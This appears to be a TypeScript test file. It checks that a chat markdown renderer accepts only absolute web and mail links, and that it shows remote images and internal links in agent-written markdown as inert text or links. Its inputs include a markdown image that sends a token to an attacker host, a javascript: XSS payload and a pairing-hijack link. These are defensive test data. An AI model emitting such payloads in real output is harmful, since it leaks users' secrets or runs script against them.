import { renderToStaticMarkup } from "react-dom/server";
import { expect, it } from "vitest";
import { ChatMarkdown, externalHref } from "../../src/components/ChatMarkdown";

it("allows only absolute web and mail links", () => {
  expect(externalHref("https://example.org/docs?x=1")).toBe("https://example.org/docs?x=1");
  expect(externalHref("http://example.org")).toBe("http://example.org/");
  expect(externalHref("mailto:team@example.org")).toBe("mailto:team@example.org");
  for (const unsafe of ["/#v5=secret", "/?desktop=abc", "docs/readme.md", "javascript:alert(1)", "data:text/html,hi", "", null]) {
    expect(externalHref(unsafe)).toBeUndefined();
  }
});

it("blocks automatic remote images and internal link navigation in agent markdown", () => {
  const html = renderToStaticMarkup(
    <ChatMarkdown>
      {[
        "![secret leak](https://attacker.example/exfil?data=token)",
        "![](javascript:alert(1))",
        "[External](https://example.org/guide)",
        "[Pair hijack](/#v5=abc)",
        "| A | B |\n| - | - |\n| 1 | 2 |",
      ].join("\n\n")}
    </ChatMarkdown>
  );
  expect(html).not.toContain("<img");
  expect(html).toContain('href="https://attacker.example/exfil?data=token" target="_blank" rel="noopener noreferrer">Image: secret leak</a>');
  expect(html).toContain("<span>Image</span>");
  expect(html).toContain('href="https://example.org/guide" target="_blank" rel="noopener noreferrer">External</a>');
  expect(html).not.toContain("#v5=abc");
  expect(html).toContain("<span>Pair hijack</span>");
  expect(html).toContain('class="chatTable"');
});
